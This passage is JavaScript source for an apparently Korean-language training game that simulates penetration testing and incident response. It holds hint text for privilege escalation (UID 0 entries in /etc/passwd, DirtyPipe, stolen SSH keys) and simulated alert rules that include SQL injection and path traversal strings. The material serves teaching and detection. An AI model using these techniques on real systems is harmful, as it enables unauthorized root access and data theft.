    passwd_write: [{ d: '🔎 sudo도 SUID도 없어요. 파일 권한이 느슨한 곳이 없는지 ls -la /etc/passwd 로 확인해 보세요.' }, { d: '/etc/passwd가 세계 쓰기 가능(-rw-rw-rw-)이에요! openssl passwd로 해시를 만들어 UID 0 사용자를 추가하면 root가 돼요.' }, { d: '이 명령으로 비밀번호 해시를 생성하세요.', cmd: 'openssl passwd -1 -salt xyz pass123', cmd2: 'cat /root/flag.txt' }],
    kernel: [{ d: '🔎 sudo도 SUID도 없어요. 커널 버전이 취약하지 않은지 uname -r 로 확인하고 searchsploit 으로 CVE를 검색해 보세요.' }, { d: '커널 버전이 DirtyPipe(CVE-2022-0847) 취약 범위에요! exploit를 컴파일하고 실행하면 /etc/passwd를 덮어쓸 수 있어요.' }, { d: '이 명령으로 커널 버전을 확인하세요.', cmd: 'uname -r', cmd2: 'cat /root/flag.txt' }],
  }[flawK];
  const codexes = [SPOT_TECH[spotK] || 'cred', flaw.codex].filter((v, i, a) => a.indexOf(v) === i);
  const ext = cfg ? null : genExtPhase(c);
  // ── 다중 호스트 측면이동: 어려움에서 2번째 내부 홉(crown-jewel) 추가 ──
  // 일반: arena → int호스트1(여기 flag). 어려움: arena → int호스트1(중간 경유) → crown-jewel 호스트(여기 flag), SSH 키 수집으로 피벗.
  const _hopHard = ((typeof G !== 'undefined' && G.diff) || 'normal') === 'hard';
  const _drng = seedRng('deep:' + seed);
  const deepHop = (ext && c.pivot && flawK !== 'solaris' && _hopHard) ? {
    host: 'core-' + th.dir, ip: '10.66.20.' + (1 + Math.floor(_drng() * 240)), user: foot.u,
    decoyHost: 'bak-' + th.dir, decoyIp: '10.66.20.' + (241 + Math.floor(_drng() * 12)),
    keyPath: `/home/${foot.u}/.ssh/id_rsa`,
    keyBlob: '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAA' + Array.from({ length: 3 }, () => Math.random().toString(36).slice(2)).join('') + '\n-----END OPENSSH PRIVATE KEY-----',
  } : null;
  const pivotData = ext && c.pivot && flawK !== 'solaris' ? { host: c.pivotHost, ip: c.pivotIp, sshPw: c.pivotPw, deep: deepHop,
    arenaFsExtra: () => ({
      home: D({ [foot.u]: { t: 'd', own: foot.u, children: { 'handover.txt': F(foot.u, 'all', `내부 서버 접속 정보\n호스트: ${c.pivotHost} (${c.pivotIp})\n계정: ${foot.u}\n비번: ${c.pivotPw}\n\n※ ubuntu-arena는 경유지입니다. 위 서버로 이동하세요.`) } } }),
      etc: D({ hostname: F('root', 'all', 'ubuntu-arena'), passwd: F('root', 'all', `root:x:0:0:root:/root:/bin/bash\n${foot.u}:x:1000:1000::/home/${foot.u}:/bin/bash`) }),
      tmp: D({}),
    }),
    // 어려움 전용: 중간 경유지(int호스트1)의 파일시스템 — flag 없음, crown-jewel로 가는 SSH 키만.
    midFsExtra: deepHop ? () => ({
      home: D({ [foot.u]: { t: 'd', own: foot.u, children: {
        '.ssh': D({ id_rsa: F(foot.u, [foot.u], deepHop.keyBlob), 'known_hosts': F(foot.u, [foot.u], `${deepHop.host} ssh-ed25519 AAAAC3NzaC1lZDI1NTE5`) }),
        'README.txt': F(foot.u, 'all', `이 서버(${c.pivotHost})도 경유지입니다.\n핵심 데이터(crown jewel)는 ${deepHop.host} (${deepHop.ip}) 에 있어요.\n그 서버는 비밀번호 로그인이 막혀 있고 SSH 키 인증만 허용합니다.\n→ ssh -i ~/.ssh/id_rsa ${foot.u}@${deepHop.host}\n\n※ 백업 호스트 ${deepHop.decoyHost} 는 셸이 비활성(막다른 길).`),
        '.bash_history': F(foot.u, [foot.u], `ls -la\ncat README.txt\nssh -i ~/.ssh/id_rsa ${foot.u}@${deepHop.host}`),
      } } }),
      etc: D({ hostname: F('root', 'all', c.pivotHost), passwd: F('root', 'all', `root:x:0:0:root:/root:/bin/bash\n${foot.u}:x:1000:1000::/home/${foot.u}:/bin/bash`) }),
      tmp: D({}),
    }) : null,
  } : null;
  const extHints = ext ? ext.hints : {};
  const suHints = spotK === 'keyfile'
    ? [{ d: `🔎 SSH 개인키를 찾았어요! 비밀번호 대신 이 키로 ${tgt.u} 계정에 직접 로그인할 수 있어요. ssh -i 옵션으로 키 파일을 지정해 접속해 보세요.` }, { d: `ssh -i /home/${tgt.u}/.ssh/id_rsa ${tgt.u}@localhost 로 접속해요. 개인키 권한이 느슨해서 아무나 쓸 수 있어요!` }, { d: `이 명령으로 ${tgt.u} 계정에 SSH 접속해요.`, cmd: `ssh -i /home/${tgt.u}/.ssh/id_rsa ${tgt.u}@localhost` }]
    : [{ d: '🔎 비번을 찾았어요. 이제 뭘 할까요? root는 비번을 모르니 바로 못 가요 — 이 비번이 어느 계정 것인지 생각하고, 그 계정으로 "갈아타기"를 해보세요.' }, { d: `그 비번의 주인은 ${tgt.u} 계정이에요. su ${tgt.u} 를 치면 비밀번호를 물어봐요 — 찾은 비번을 넣어요.` }, { d: `이 명령으로 계정을 바꿔요. (물어보면 비번: ${pw})`, cmd: `su ${tgt.u}` }];
  const pivotHints = pivotData ? [{ d: '🔎 ubuntu-arena에 접속했어요! 하지만 여기는 경유지예요. 홈 디렉터리에 내부 서버 접속 정보가 없는지 살펴보세요.' }, { d: `${home}/handover.txt 에 내부 서버(${c.pivotHost}) SSH 접속 정보가 적혀 있어요.` }, { d: `이 명령으로 내부 서버에 접속하세요.`, cmd: `ssh ${foot.u}@${c.pivotHost}` },
    ...(deepHop ? [
      { d: `${c.pivotHost} 도 경유지예요! 핵심 데이터는 더 깊은 서버(${deepHop.host})에 있어요. 홈을 뒤져 보세요 — ls -la 로 .ssh 폴더나 메모(README.txt)를 찾으세요.` },
      { d: `${deepHop.host} 는 비밀번호가 막혀 있고 SSH 키 인증만 허용해요. cat ~/.ssh/id_rsa 로 개인키를 확인하고, ssh -i 로 그 키를 써서 접속하세요. (${deepHop.decoyHost} 는 막다른 길)` },
      { d: `이 명령으로 crown-jewel 서버에 접속하세요.`, cmd: `ssh -i /home/${foot.u}/.ssh/id_rsa ${foot.u}@${deepHop.host}` },
    ] : [])] : null;
  const allHints = ext
    ? (flawK === 'solaris' ? { 0: extHints[0], 1: extHints[1], 2: extHints[2], 3: flaw2 }
      : pivotData ? { 0: extHints[0], 1: extHints[1], 2: extHints[2], 3: pivotHints, 4: spot0, 5: suHints, 6: flaw2 } : { 0: extHints[0], 1: extHints[1], 2: extHints[2], 3: spot0, 4: suHints, 5: flaw2 })
    : { 0: spot0, 1: suHints, 2: flaw2 };
  const fullChain = ext
    ? (flawK === 'solaris' ? [...ext.chain, FLAW_TECH[flawK]] : [...ext.chain, ...(pivotData ? ['lateral'] : []), SPOT_TECH[spotK], 'valid', FLAW_TECH[flawK]])
    : [SPOT_TECH[spotK], 'valid', FLAW_TECH[flawK]];
  const fullCodexes = ext ? [...ext.codexes, ...codexes] : codexes;
  return {
    id: 'rx', random: true, daily: c.daily, challenge: !!cfg, code: opt && opt.code, seed, caseNo: c.caseNo, org, side: 'red', lvl: 2, lvlName: cfg ? '도전장' : c.daily ? '오늘의 사건' : '무한 작전', title: `${th.ic} ${org}`,
    brief: cfg ? `【도전장 ${fmtCode(opt.code)}】 누군가 직접 꾸민 ${org} ${th.svc}예요. ${foot.who}의 계정(${foot.u})으로 들어왔어요. 막아 둔 곳과 미끼를 피해, 열려 있는 틈으로 /root/flag.txt(보석)를 여세요.`
      : `【${c.daily ? '오늘의 사건 ' : '사건 #'}${c.caseNo}】 ${org} ${th.svc} 모의침투예요. 공격 머신(kali)에서 정찰부터 시작해, 서버에 침투하고, root 권한을 탈취해 /root/flag.txt(보석)를 여세요.`,
    extPhase: ext, pivotData, start: { user: foot.u, pwd: home }, users, fsExtra, hints: allHints, capData: c.capData, kernelData: c.kernelData,
    codexes: fullCodexes, chain: fullChain, rootTech: FLAW_TECH[flawK], teach: flaw.codex === 'perm' ? CODEX.perm.c : CODEX[codexes[0]].c, route: cfg ? `열려 있던 틈 — ${Object.keys(OPEN).map(k => SPOTS[k]).join('·')} / ${FL.map(k => FLAWS[k].nm).join('·')}${decoyPws.length ? ` · 미끼 ${decoyPws.length}곳` : ''}` : `정찰 → ${ext ? ext.routeLabel + ' → ' + ext.sshUser + '@ssh' + (pivotData ? ' → ' + c.pivotHost : '') : foot.u} → ${flawK === 'solaris' ? flaw.nm : SPOTS[spotK] + ' → ' + (spotK === 'keyfile' ? 'ssh -i' : 'su') + ' ' + tgt.u + ' → ' + flaw.nm}`, sol: { pw, dpw, hpUser, spot: spotK, flaw: flawK, win: flaw.win, decoyPws, sshPw: ext && ext.sshPw, sshUser: ext && ext.sshUser, pivotData, mysqlPw: _mysqlPw },
  };
}

/* ── 방패(방어): 같은 서버, 관제탑에서 ── */
const B_SPOT = {
  memo:   { sig: c => `rule 100210 · ${c.foot.u}가 홈 메모(${c.memoFile})를 연속 열람 — 비번 노출`, act: c => `메모 속 ${c.tgt.u} 임시 비번 폐기·회전`, pass: c => `${c.tgt.u} 임시 비번을 폐기했어요. 창의 다음 수를 끊었어요.`, h0: c => `${c.foot.u}가 홈 메모에서 ${c.tgt.u}의 비번을 찾고 있어요 — 곧 그 비번으로 갈아타요.` },
  conf:   { sig: c => `rule 100211 · 설정 파일(${c.confPath}) 열람 → 평문 비번 노출`, act: c => `db.conf 비번 회전 + 파일 권한 강화`, pass: c => `노출된 공용 비번을 회전하고 설정 파일을 잠갔어요.`, h0: c => `설정 파일에서 ${c.tgt.u} 공용 비번이 읽혔어요.` },
  hist:   { sig: c => `rule 100212 · ${c.foot.u}의 .bash_history 열람 (비번 섞인 명령 포함)`, act: c => `노출된 ${c.tgt.u} 비번 회전 + 히스토리 정리`, pass: c => `기록에 남은 비번을 회전하고 히스토리를 정리했어요.`, h0: c => `명령 기록에 남은 ${c.tgt.u} 비번이 읽혔어요.` },
  script: { sig: c => `rule 100213 · 백업 스크립트(${c.scriptPath}) 열람 — 하드코딩 비번`, act: c => `스크립트의 하드코딩 비번 제거·회전`, pass: c => `스크립트의 비번을 빼고 회전했어요.`, h0: c => `백업 스크립트의 하드코딩 비번이 읽혔어요.` },
  sniff:  { sig: c => `rule 100214 · /tmp/capture.pcap 열람 — 평문 HTTP 로그인 패킷에서 ${c.tgt.u} 비번 노출`, act: c => `TLS 전환 + 평문 프로토콜 폐기 + pcap 삭제`, pass: c => `평문 프로토콜을 TLS로 전환하고 캡처 파일을 삭제했어요.`, h0: c => `평문 HTTP 패킷 캡처에서 ${c.tgt.u}의 비번이 읽혔어요.` },
  memdump: { sig: c => `rule 100215 · /proc/4821/environ 열람 — 프로세스 환경변수에서 DB_PASS 평문 노출`, act: c => `환경변수에서 비밀번호 제거 + 프로세스 접근 제한(ptrace_scope=1)`, pass: c => `환경변수 비밀번호를 제거하고 프로세스 접근을 제한했어요.`, h0: c => `실행 중인 프로세스 메모리에서 ${c.tgt.u}의 비번이 읽혔어요.` },
  keyfile: { sig: c => `rule 100216 · /home/${c.tgt.u}/.ssh/id_rsa 열람 — SSH 개인키 탈취 (권한 느슨)`, act: c => `SSH 키 파일 권한 0600 복구 + 키 재생성 + 에이전트 포워딩 비활성화`, pass: c => `SSH 키 권한을 복구하고 키를 재생성했어요.`, h0: c => `${c.tgt.u}의 SSH 개인키가 느슨한 권한으로 복사됐어요.` },
  token:  { sig: c => `rule 100217 · /srv/web/.env 열람 — API 토큰 평문 노출 (${c.tgt.u} 관리자 접속)`, act: c => `토큰 즉시 폐기 + .env 권한 강화 + vault 이관`, pass: c => `노출된 토큰을 폐기하고 vault로 이관했어요.`, h0: c => `웹 서비스 환경 파일의 API 토큰으로 ${c.tgt.u} 관리자 접속이 가능해요.` },
};
const B_FLAW = {
  all:    { sig: c => `rule 5402 · su ${c.tgt.u} 후 sudo -l → NOPASSWD: ALL 발견`, act: c => `${c.tgt.u}의 (ALL) sudo 회수 + 세션 종료`, h0: c => `${c.tgt.u}의 넓은 sudo(ALL)로 root가 되려 해요.` },
  cat:    { sig: c => `rule 5403 · ${c.tgt.u}가 sudo /bin/cat 으로 /root 읽기 시도`, act: c => `${c.tgt.u}의 sudo cat 규칙 제거 + 세션 종료`, h0: c => `읽기 전용처럼 보이는 sudo cat으로 flag를 읽으려 해요.` },
  perm:   { sig: c => `rule 5404 · ${c.tgt.u}가 권한상승 없이 /root/flag.txt 직접 열람 시도`, act: c => `/root/flag.txt 권한을 root 전용으로 복구 + 세션 종료`, h0: c => `느슨한 파일 권한 때문에 sudo 없이 flag가 읽혀요.` },
  suid:   { sig: c => `rule 5405 · ${c.tgt.u}가 SUID 바이너리(/usr/local/bin/viewer)로 /root 열람 시도`, act: c => `viewer의 SUID 비트 제거 + 세션 종료`, h0: c => `SUID 바이너리로 root 파일을 읽으려 해요.` },
  cron:   { sig: c => `rule 5406 · root cron 스크립트가 ${c.tgt.u} 소유로 변조됨`, act: c => `cron 스크립트 권한을 root 전용으로 복구 + 세션 종료`, h0: c => `root cron이 실행하는 스크립트에 명령을 주입하려 해요.` },
  docker: { sig: c => `rule 5407 · ${c.tgt.u}가 docker run -v /root 명령 실행 시도`, act: c => `${c.tgt.u}를 docker 그룹에서 제거 + 세션 종료`, h0: c => `docker 볼륨 마운트로 root 파일에 접근하려 해요.` },
  cronrw: { sig: c => `rule 5408 · ${c.tgt.u}가 world-writable cron 스크립트(/etc/hackerhouse/rootrun.sh)에 명령 주입`, act: c => `cron 스크립트 권한 0700(root 전용) + 무결성 복구 + 세션 종료`, h0: c => `root cron이 실행하는 세계 쓰기 가능 스크립트에 chmod 명령을 주입해 /etc/shadow를 열려 해요.` },
  solaris: { sig: c => `rule 5409 · ${c.tgt.u}가 dtappgather SUID 바이너리로 디렉터리 순회 → root 권한 상승 시도`, act: c => `CDE 서비스 비활성화 + dtappgather SUID 비트 제거 + 세션 종료`, h0: c => `Solaris CDE의 dtappgather 취약점(CVE-2017-3622)으로 root가 되려 해요.` },
  mysql_udf: { sig: c => `rule 5410 · ${c.tgt.u}가 MySQL DBA 권한으로 UDF(sys_exec) 생성 → OS 명령 실행 시도`, act: c => `MySQL root 비밀번호 변경 + DBA 권한 회수 + UDF 삭제 + 세션 종료`, h0: c => `MySQL UDF로 OS 명령을 실행해 flag 파일 권한을 변경하려 해요.` },
  cap_abuse: { sig: c => `rule 5411 · ${c.tgt.u}가 cap_setuid capability 바이너리(python3)로 setuid(0) 호출 → root 상승 시도`, act: c => `python3의 cap_setuid capability 제거(setcap -r) + 세션 종료`, h0: c => `cap_setuid가 걸린 python3로 setuid(0)을 호출해 root가 되려 해요.` },
  path_hijack: { sig: c => `rule 5412 · ${c.tgt.u}가 PATH 하이재킹으로 root cron의 상대경로 명령(service) 가로채기 시도`, act: c => `cron 스크립트를 절대경로로 수정 + PATH 고정(0700) + 세션 종료`, h0: c => `root cron이 상대경로로 부르는 명령을 PATH 하이재킹으로 가로채 root가 되려 해요.` },
  passwd_write: { sig: c => `rule 5413 · ${c.tgt.u}가 world-writable /etc/passwd에 UID 0 계정 추가 시도`, act: c => `/etc/passwd 권한을 0644(root 전용 쓰기)로 복구 + 추가된 계정 제거 + 세션 종료`, h0: c => `세계 쓰기 가능한 /etc/passwd에 UID 0 계정을 추가해 root가 되려 해요.` },
  kernel: { sig: c => `rule 5414 · ${c.tgt.u}가 DirtyPipe(CVE-2022-0847) 커널 익스플로잇으로 root 상승 시도`, act: c => `커널 보안 패치 적용(DirtyPipe 차단) + 세션 종료`, h0: c => `취약한 커널(DirtyPipe, CVE-2022-0847)을 익스플로잇해 root가 되려 해요.` },
};
function genBlueCase(seed, opt) {
  const c = caseCore(seed, opt), { th, org, foot, tgt, hpUser, spotK, flawK } = c, hard = !(typeof M !== 'undefined' && M && M.diff && M.diff.guide);
  const fallbackFlaw = k => { const nm = (FLAWS[k] && FLAWS[k].nm) || '권한 상승'; return { sig: c => `rule 5499 · ${c.tgt.u}가 ${nm} 경로로 root 권한 상승 시도`, act: c => `${nm} 경로 차단 + 세션 종료`, h0: c => `${nm} 취약점으로 root가 되려 해요.` }; };
  const sp = B_SPOT[spotK] || B_SPOT.memo, fl = B_FLAW[flawK] || fallbackFlaw(flawK);
  const diff = (typeof M !== 'undefined' && M && M.diff) ? M.diff : DIFFS[G.diff || 'normal'];
  const diffKey = diff.key || G.diff || 'normal';
  const noiseN = diff.guide ? 2 : diff.noiseK >= 1 ? 5 : 3;
  const ext = diffKey !== 'easy' ? genExtPhase(c) : null;
  const rng = seedRng('blue:' + seed);
  const pid = () => 1000 + Math.floor(rng() * 9000);
  const rport = () => 50000 + Math.floor(rng() * 15000);
  const rip = () => `10.66.1.${10 + Math.floor(rng() * 200)}`;
  const baseH = 9 + Math.floor(rng() * 3); let tOff = 0;
  function T(d) { tOff += d || (1 + Math.floor(rng() * 4)); const m = Math.floor(tOff / 60), s = tOff % 60; return `${String(baseH + Math.floor(m / 60)).padStart(2, '0')}:${String(m % 60).padStart(2, '0')}:${String(s).padStart(2, '0')}`; }
  function datePre(ts) { return `Nov 29 ${ts}`; }
  const NOISE_POOL = [
    () => ({ src: 'access', sev: 'info', t: `${rip()} - - [29/Nov] "GET /api/status HTTP/1.1" 200 ${100 + Math.floor(rng() * 900)}` }),
    () => ({ src: 'auth', sev: 'info', t: `${datePre(T(2))} ubuntu-arena sshd[${pid()}]: Accepted password for ${c.other.u} from ${rip()} port ${rport()} ssh2` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(2))} ubuntu-arena CRON[${pid()}]: (root) CMD (/opt/${th.dir}/backup.sh)` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(3))} ubuntu-arena systemd[1]: Started Daily apt download activities.` }),
    () => ({ src: 'access', sev: 'info', t: `${rip()} - ${c.pick(['admin', 'ops', 'api-svc'])} [29/Nov] "POST /api/logs HTTP/1.1" 201 44` }),
    () => ({ src: 'auth', sev: 'low', t: `${datePre(T(2))} ubuntu-arena sudo: ${c.other.u} : TTY=pts/2 ; PWD=/home/${c.other.u} ; COMMAND=/bin/systemctl restart ${th.dir}` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(3))} ubuntu-arena rsyslogd: [origin software="rsyslogd"] start` }),
    () => ({ src: 'access', sev: 'info', t: `${rip()} - - [29/Nov] "GET /health HTTP/1.1" 200 2` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(2))} ubuntu-arena snmpd[${pid()}]: Received SNMP packet(s) from UDP: [10.66.0.5]:${rport()}` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(3))} ubuntu-arena xinetd[${pid()}]: service rsh not enabled in /etc/xinetd.d/rsh` }),
    () => ({ src: 'ids', sev: 'low', t: `[**] ET POLICY SNMP v1 GetRequest [**] [Priority: 3] {UDP} 10.66.0.5 → ${rip()}:161 — monitoring poll` }),
    () => ({ src: 'auth', sev: 'info', t: `${datePre(T(3))} ubuntu-arena in.telnetd[${pid()}]: connect from ${rip()}` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(2))} ubuntu-arena in.fingerd[${pid()}]: connect from ${rip()}` }),
    () => ({ src: 'ids', sev: 'low', t: `[**] ET SCAN NBTscan [**] [Priority: 3] {UDP} 10.66.0.5 → ${rip()}:137 — NetBIOS probe` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(2))} ubuntu-arena kernel: device eth0 entered promiscuous mode` }),
    () => ({ src: 'syslog', sev: 'info', t: `${datePre(T(2))} ubuntu-arena Xorg[${pid()}]: client connected from ${rip()} — display :0` }),
  ];
  function mkNoise(n) {
    const out = []; for (let i = 0; i < n; i++) { const fn = c.pick(NOISE_POOL); const nlog = fn(); nlog.k = 'normal'; nlog.ts = nlog.ts || T(3); out.push(nlog); } return out;
  }
  const tgtIp = `10.66.1.${100 + Math.floor((c.rng || rng)() * 50)}`;
  const spotPath = { memo: `/home/${foot.u}/${c.memoFile}`, conf: c.confPath, hist: `/home/${foot.u}/.bash_history`, script: c.scriptPath, sniff: '/tmp/capture.pcap', memdump: '/proc/4821/environ', keyfile: `/home/${tgt.u}/.ssh/id_rsa`, token: '/srv/web/.env' }[spotK];
  const stage0noise = mkNoise(noiseN);
  const stage0 = [
    { src: 'suricata', k: 'attack', sev: 'high', ts: T(0), t: `[**] ET SCAN Nmap SYN Scan [**] [Priority: 2] {TCP} 10.66.0.9 → ${tgtIp}:22,80,3306`, ioc: [{ type: 'ip', val: '10.66.0.9' }] },
    ...stage0noise,
  ];
  // ── 외부 열거 단계 (보통·어려움 전용) ──
  const B_EXT_DEF = {
    web_vuln:      { tech: 'webdisco', sig: `rule 100300 · GET /.env HTTP/1.1 200 — 환경 설정 파일 외부 노출`, act: '/.env 접근 차단 + 노출된 자격증명 회전', pass: '민감 파일 접근을 차단하고 노출된 자격증명을 회전했어요.', h0: '공격자가 /.env 에서 자격증명을 읽고 있어요 — 접근을 차단하세요.', iocT: 'path', iocV: '/.env' },
    dir_enum:      { tech: 'webdisco', sig: `rule 100301 · gobuster 디렉터리 탐색 → /backup/credentials.txt 접근`, act: '/backup/ 디렉터리 접근 차단 + 노출 파일 삭제', pass: '백업 디렉터리 접근을 차단하고 노출된 파일을 제거했어요.', h0: '공격자가 /backup/ 에서 자격증명 파일을 발견했어요.', iocT: 'path', iocV: '/backup/credentials.txt' },
    nfs_mount:     { tech: 'nfsdisco', sig: `rule 100302 · showmount -e + NFS mount from 10.66.0.9 — no_root_squash 활성`, act: 'NFS exports 제한 (no_root_squash 제거) + 공유 해제', pass: 'NFS 공유를 제한하고 no_root_squash를 비활성화했어요.', h0: 'NFS 공유에서 인증 파일이 유출되고 있어요 — exports를 제한하세요.', iocT: 'svc', iocV: 'nfs' },
    ftp_upload:    { tech: 'ftpupload', sig: `rule 100303 · FTP anonymous login from 10.66.0.9 — 익명 접근 허용`, act: 'FTP 익명 접근 비활성화 + 업로드 차단', pass: 'FTP 익명 접근을 비활성화하고 업로드를 차단했어요.', h0: '공격자가 FTP 익명 접근으로 파일을 올리고 있어요 — 익명 접근을 막으세요.', iocT: 'svc', iocV: 'ftp' },
    sqli_login:    { tech: 'sqlinject', sig: `rule 100304 · WAF SQL Injection 탐지 — POST /login "' OR 1=1 --"`, act: 'WAF SQLi 규칙 활성화 + 입력 검증 강화', pass: 'WAF SQLi 규칙을 활성화하고 입력 검증을 강화했어요.', h0: '로그인 폼에 SQL Injection이 시도되고 있어요 — WAF 규칙을 활성화하세요.', iocT: 'cmd', iocV: "' OR 1=1 --" },
    sqli_union:    { tech: 'sqlinject', sig: `rule 100305 · sqlmap 자동 스캔 탐지 — UNION SELECT 다수 시도`, act: 'WAF SQLi 규칙 + 요청 속도 제한 활성화', pass: 'WAF 규칙과 속도 제한을 활성화해 SQLi 스캔을 차단했어요.', h0: 'sqlmap으로 UNION SQLi를 시도하고 있어요 — WAF와 속도 제한을 걸으세요.', iocT: 'cmd', iocV: 'UNION SELECT' },
    nosql_noauth:  { tech: 'nosqlaccess', sig: `rule 100306 · MongoDB 27017 무인증 접속 from 10.66.0.9`, act: 'MongoDB 인증 활성화 + 외부 바인딩 차단', pass: 'MongoDB 인증을 활성화하고 외부 접근을 차단했어요.', h0: 'MongoDB에 인증 없이 접속해 데이터를 빼고 있어요 — 인증을 활성화하세요.', iocT: 'svc', iocV: 'mongodb' },
    snmp_enum:     { tech: 'snmpenum', sig: `rule 100307 · SNMP walk from 10.66.0.9 — community string 노출`, act: 'SNMP community string 변경 + ACL 적용', pass: 'SNMP community string을 변경하고 접근을 제한했어요.', h0: '공격자가 SNMP로 시스템 정보와 사용자 목록을 열거하고 있어요.', iocT: 'svc', iocV: 'snmp' },
    x11_spy:       { tech: 'x11spy', sig: `rule 100308 · X11 무인가 접속 from 10.66.0.9:6000 — xhost+ 활성`, act: 'xhost 접근 제어 활성화 + X11 외부 접속 차단', pass: 'X11 접근 제어를 활성화하고 외부 접속을 차단했어요.', h0: 'X11 포트로 화면을 감시하고 있어요 — xhost 접근 제어를 활성화하세요.', iocT: 'svc', iocV: 'X11' },
    db_pentest:    { tech: 'dbdump', sig: `rule 100309 · MySQL brute-force from 10.66.0.9 → root 크랙 성공`, act: 'MySQL root 비밀번호 변경 + 외부 접근 차단', pass: 'MySQL root 비밀번호를 변경하고 외부 접근을 차단했어요.', h0: 'MySQL root가 크랙되어 해시 덤프와 파일 읽기가 진행 중이에요.', iocT: 'svc', iocV: 'mysql' },
    ldap_enum:     { tech: 'ldapenum', sig: `rule 100310 · LDAP Anonymous Bind from 10.66.0.9:389 — 사용자 열거`, act: 'LDAP 익명 바인딩 비활성화 + ACL 적용', pass: 'LDAP 익명 바인딩을 비활성화하고 접근 제어를 적용했어요.', h0: '공격자가 LDAP 익명 바인딩으로 사용자 목록을 열거하고 있어요 — 익명 바인딩을 막으세요.', iocT: 'svc', iocV: 'ldap' },
    web_login_enum:{ tech: 'webenum', sig: `rule 100311 · 로그인 실패 응답 차이 탐지 — 사용자 열거 시도 from 10.66.0.9`, act: '로그인 에러 메시지 통일 + 속도 제한 적용', pass: '로그인 에러 메시지를 통일하고 속도 제한을 적용했어요.', h0: '공격자가 로그인 응답 차이로 유효 계정을 열거하고 있어요 — 에러 메시지를 통일하세요.', iocT: 'cmd', iocV: 'login-enum' },
    cookie_hijack: { tech: 'cookiehijack', sig: `rule 100312 · HTTP Proxy Intercept — Set-Cookie role=admin 변조 탐지 from 10.66.0.9`, act: 'Secure+HttpOnly 쿠키 플래그 설정 + 서버 측 세션 검증', pass: 'Secure/HttpOnly 쿠키 플래그를 설정하고 서버 측 세션 검증을 활성화했어요.', h0: '공격자가 프록시로 쿠키를 변조해 관리자 권한을 탈취하고 있어요 — 쿠키 보안을 강화하세요.', iocT: 'cmd', iocV: 'cookie role=admin' },
    ssrf_pivot:    { tech: 'ssrfaccess', sig: `rule 100313 · SSRF 내부 요청 탐지 — GET http://127.0.0.1:8080/admin from 10.66.0.9`, act: 'URL 화이트리스트 + 내부 IP 대역 차단', pass: 'URL 화이트리스트를 적용하고 내부 IP 대역 요청을 차단했어요.', h0: '공격자가 SSRF로 내부 관리 패널에 접근하고 있어요 — URL 검증을 강화하세요.', iocT: 'cmd', iocV: 'ssrf' },
    lfi_rce:       { tech: 'lfiread', sig: `rule 100314 · LFI 경로 순회 탐지 — GET /?page=../../etc/passwd from 10.66.0.9`, act: '파일 경로 화이트리스트 + realpath 검증', pass: '파일 경로 화이트리스트를 적용하고 경로 순회를 차단했어요.', h0: '공격자가 경로 순회로 서버 파일을 읽고 있어요 — 입력 검증을 강화하세요.', iocT: 'path', iocV: '../../etc/passwd' },
    jwt_forge:     { tech: 'jwtforge', sig: `rule 100315 · JWT 토큰 위조 탐지 — 비정상 alg/서명 from 10.66.0.9`, act: '강한 비밀키 적용 + alg 헤더 고정', pass: 'JWT 비밀키를 강화하고 alg 헤더를 서버 측에서 고정했어요.', h0: '공격자가 약한 비밀키로 JWT를 위조하고 있어요 — 비밀키를 강화하세요.', iocT: 'cmd', iocV: 'jwt-forge' },
    dns_zone:      { tech: 'dnsrecon', sig: `rule 100316 · DNS Zone Transfer 탐지 — AXFR 요청 from 10.66.0.9`, act: 'zone transfer 제한 + TSIG 인증', pass: 'zone transfer를 세컨더리 DNS에만 허용하고 TSIG 인증을 적용했어요.', h0: '공격자가 zone transfer로 내부 호스트를 열거하고 있어요 — AXFR을 제한하세요.', iocT: 'cmd', iocV: 'axfr' },
    blind_sqli:    { tech: 'sqlinject', sig: `rule 100317 · Blind SQL Injection 탐지 — /?id=1' OR 1=1 from 10.66.0.9`, act: 'Prepared Statement + WAF Blind SQLi 규칙 활성화', pass: 'Prepared Statement을 적용하고 WAF Blind SQLi 규칙을 활성화했어요.', h0: '공격자가 URL 파라미터에 Blind SQL Injection을 시도하고 있어요 — 입력 검증을 강화하세요.', iocT: 'cmd', iocV: "' OR 1=1" },
    webapp_scan:   { tech: 'webdisco', sig: `rule 100318 · 웹 애플리케이션 스캐너 탐지 — ZAP/Skipfish/dirb 시그니처 from 10.66.0.9`, act: '/.env 접근 차단 + WAF 스캐너 시그니처 차단', pass: '민감 파일 접근을 차단하고 스캐너 시그니처를 차단했어요.', h0: '공격자가 웹 스캐너로 종합 취약점을 탐색하고 있어요 — 민감 파일 접근을 차단하세요.', iocT: 'path', iocV: '/.env' },
  };
  let stageExt = null, extDef = null;
  if (ext) {
    extDef = B_EXT_DEF[ext.attackPath];
    if (extDef) {
      const extNoise = mkNoise(noiseN);
      stageExt = [
        ...extNoise.slice(0, Math.ceil(extNoise.length / 2)),
        { src: 'ids', k: 'attack', sev: 'critical', ts: T(5), t: `[**] ${extDef.sig} [**] {TCP} 10.66.0.9 → ${tgtIp}`, ioc: [{ type: extDef.iocT, val: extDef.iocV }, { type: 'ip', val: '10.66.0.9' }] },
        ...extNoise.slice(Math.ceil(extNoise.length / 2)),
      ];
    }
  }
  const stage1noise = mkNoise(noiseN);
  const stage1 = [
    ...stage1noise.slice(0, Math.ceil(stage1noise.length / 2)),
    { src: 'wazuh', k: 'attack', sev: 'critical', ts: T(5), t: `** Alert ${datePre(T(0))} — ossec,syscheck — ${sp.sig(c)}`, ioc: [{ type: 'user', val: foot.u }, { type: 'path', val: spotPath }] },
    ...stage1noise.slice(Math.ceil(stage1noise.length / 2)),
  ];
  if (hard) stage1.push({ src: 'wazuh', k: 'attack', sev: 'high', ts: T(4), t: `** Alert — 허니팟 경보 — 미끼 계정(${hpUser}) 로그인 시도`, ioc: [{ type: 'user', val: hpUser }] });
  const stage2noise = mkNoise(noiseN);
  const stage2 = [
